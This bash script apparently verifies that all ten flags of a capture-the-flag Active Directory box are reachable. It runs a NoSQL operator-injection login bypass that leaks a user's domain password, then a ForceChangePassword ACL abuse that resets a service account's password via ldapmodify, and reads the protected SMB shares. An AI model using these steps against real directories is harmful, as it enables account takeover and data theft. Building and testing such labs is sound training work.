#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, same
# as every other box in this series. Drives the REAL exploit chain --
# a genuine NoSQL operator-injection auth bypass against
# search-intranet, then a genuine ForceChangePassword AD ACL abuse
# (a plain ldapmodify unicodePwd replace, no old password, bound as
# the low-privilege account itself) -- not a shortcut around either.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2223
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
DOMAIN="DOMAINZERO"
BASE_DN="DC=domainzero,DC=local"
JCARTER_USER="jcarter"
JCARTER_PASSWORD="Meridian-Newhire-24!"  # fixed/narrative -- recovered via the NoSQL injection below
SVC_REPORTS_USER="svc-reports"
NEW_SVC_REPORTS_PASSWORD="Svc-Reports-Reset-77!"  # chosen here, not a fixed credential the box ships with

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-expert-directory:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

smb_get() {
    local share="$1" filename="$2" user="${3:-}" password="${4:-}"
    local auth_arg="-N"
    # Single-quoted (not double) so the remote shell preserves the
    # literal backslash in DOMAIN\user and doesn't try to interpret the
    # password's own '!' -- confirmed necessary by an earlier box in
    # this project.
    [ -n "$user" ] && auth_arg="-U '${DOMAIN}\\${user}%${password}'"
    SSH "smbclient //localhost/${share} ${auth_arg} -c 'get ${filename} /tmp/smbget_out'" >/dev/null
    SSH "cat /tmp/smbget_out"
}

ldap_attr() {
    local bind_user="$1" bind_password="$2" base="$3" filter="$4" attr="$5"
    SSH "LDAPTLS_REQCERT=never ldapsearch -x -H ldaps://localhost -D 'CN=${bind_user},CN=Users,${BASE_DN}' -w '${bind_password}' -b '${base}' '${filter}' ${attr}" \
        | python3 -c "
import sys
lines = sys.stdin.read().splitlines()
unfolded = []
for line in lines:
    if line.startswith(' ') and unfolded:
        unfolded[-1] += line[1:]
    else:
        unfolded.append(line)
for line in unfolded:
    if line.startswith('$attr:'):
        print(line.split(':', 1)[1].strip())
        break
"
}

# Builds the JSON request body via Python's json.dumps rather than
# hand-escaping nested quotes in bash -- same fix applied project-wide
# after an earlier box's own inline-quoted escape silently broke.
search_intranet_login() {
    local body_py="$1"
    local body
    body=$(python3 -c "$body_py")
    SSH "curl -s -X POST http://localhost:8080/login -H 'Content-Type: application/json' --data-binary @-" <<< "$body"
}

SSH "command -v smbclient >/dev/null 2>&1 || sudo apt-get install -y -qq smbclient >/dev/null 2>&1"
SSH "command -v curl >/dev/null 2>&1 || sudo apt-get install -y -qq curl >/dev/null 2>&1"

echo "== Flag 1-2: guest SMB recon on directory's staff-notices share =="
WELCOME=$(smb_get "staff-notices" "welcome.txt")
F1=$(echo "$WELCOME" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
ROLLOUT=$(smb_get "staff-notices" "app-rollout.txt")
F2=$(echo "$ROLLOUT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
echo "$ROLLOUT" | grep -qi "search-intranet\|8080" || { echo "app-rollout.txt doesn't point at search-intranet" >&2; exit 1; }

echo "== Flag 3: recon note on search-intranet's own index page =="
INDEX=$(SSH "curl -s http://localhost:8080/")
F3=$(echo "$INDEX" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Confirming the login gate actually gates (wrong credential denied) =="
DENIED=$(search_intranet_login "import json; print(json.dumps({'username': 'jcarter', 'password': 'definitely-wrong'}))")
echo "$DENIED" | grep -q "Login failed" || { echo "wrong credential was not denied: $DENIED" >&2; exit 1; }

echo "== Flag 4: NoSQL operator-injection auth bypass -- {\"\$ne\": null} as the password =="
LOGIN_RESULT=$(search_intranet_login "import json; print(json.dumps({'username': 'jcarter', 'password': {'\$ne': None}}))")
F4=$(echo "$LOGIN_RESULT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"
RECOVERED_PASSWORD=$(echo "$LOGIN_RESULT" | python3 -c "import json,sys; print(json.load(sys.stdin)['directory_password'])")
[ "$RECOVERED_PASSWORD" = "$JCARTER_PASSWORD" ] || { echo "search-intranet didn't hand back jcarter's real AD password" >&2; exit 1; }

echo "== Confirming the recovered password is genuinely jcarter's real AD credential =="
WHOAMI=$(ldap_attr "$JCARTER_USER" "$JCARTER_PASSWORD" "$BASE_DN" "(cn=${JCARTER_USER})" "cn")
echo "$WHOAMI" | grep -qi "$JCARTER_USER" || { echo "jcarter's recovered password didn't bind against the real AD DC" >&2; exit 1; }

echo "== Flag 5: svc-reports's own description, the reward for inspecting it as jcarter and =="
echo "== discovering the ForceChangePassword ACE sitting on it =="
DESC_SVC=$(ldap_attr "$JCARTER_USER" "$JCARTER_PASSWORD" "$BASE_DN" "(cn=${SVC_REPORTS_USER})" "description")
F5=$(echo "$DESC_SVC" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

NEW_PW_B64=$(python3 -c "import base64; print(base64.b64encode('\"${NEW_SVC_REPORTS_PASSWORD}\"'.encode('utf-16-le')).decode())")

echo "== Confirming the ACE is genuinely scoped -- jcarter canNOT do the same to an unrelated account =="
UNRELATED_LDIF=$(cat <<EOF
dn: CN=Administrator,CN=Users,${BASE_DN}
changetype: modify
replace: unicodePwd
unicodePwd:: ${NEW_PW_B64}
EOF
)
SSH "cat > /tmp/unrelated_reset.ldif" <<< "$UNRELATED_LDIF"
UNRELATED_RESULT=$(SSH "LDAPTLS_REQCERT=never ldapmodify -x -H ldaps://localhost -D 'CN=${JCARTER_USER},CN=Users,${BASE_DN}' -w '${JCARTER_PASSWORD}' -f /tmp/unrelated_reset.ldif 2>&1" || true)
echo "$UNRELATED_RESULT" | grep -qi "insufficient access" || { echo "jcarter was NOT denied resetting an unrelated account's password -- the ACE isn't properly scoped" >&2; exit 1; }

echo "== THE real exploit: ForceChangePassword -- jcarter resets svc-reports's password with =="
echo "== NO old password required, purely off the ACE discovered above =="
RESET_LDIF=$(cat <<EOF
dn: CN=${SVC_REPORTS_USER},CN=Users,${BASE_DN}
changetype: modify
replace: unicodePwd
unicodePwd:: ${NEW_PW_B64}
EOF
)
SSH "cat > /tmp/reset_svc_reports.ldif" <<< "$RESET_LDIF"
SSH "LDAPTLS_REQCERT=never ldapmodify -x -H ldaps://localhost -D 'CN=${JCARTER_USER},CN=Users,${BASE_DN}' -w '${JCARTER_PASSWORD}' -f /tmp/reset_svc_reports.ldif"

echo "== Flags 6-7: reports-archive, now reachable with the fresh svc-reports credential =="
REPORTS_README=$(smb_get "reports-archive" "readme.txt" "$SVC_REPORTS_USER" "$NEW_SVC_REPORTS_PASSWORD")
F6=$(echo "$REPORTS_README" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"
QUARTERLY=$(smb_get "reports-archive" "quarterly-notes.txt" "$SVC_REPORTS_USER" "$NEW_SVC_REPORTS_PASSWORD")
F7=$(echo "$QUARTERLY" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Confirming the share gate actually gates (jcarter alone can't open it) =="
DENIED_SHARE=$(SSH "smbclient //localhost/reports-archive -U '${DOMAIN}\\${JCARTER_USER}%${JCARTER_PASSWORD}' -c 'get readme.txt /tmp/x' 2>&1" || true)
echo "$DENIED_SHARE" | grep -q "NT_STATUS_ACCESS_DENIED" || { echo "jcarter wasn't denied on reports-archive" >&2; exit 1; }

echo "== Flags 8-9: it-vault, same fresh credential =="
HANDOFF=$(smb_get "it-vault" "handoff.txt" "$SVC_REPORTS_USER" "$NEW_SVC_REPORTS_PASSWORD")
F8=$(echo "$HANDOFF" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"
CLOSING=$(smb_get "it-vault" "closing-note.txt" "$SVC_REPORTS_USER" "$NEW_SVC_REPORTS_PASSWORD")
F9=$(echo "$CLOSING" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"

echo "== Flag 10: the AD-native capstone -- Domain Admins' own info attribute =="
INFO_DA=$(ldap_attr "$SVC_REPORTS_USER" "$NEW_SVC_REPORTS_PASSWORD" "$BASE_DN" "(cn=Domain Admins)" "info")
F10=$(echo "$INFO_DA" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
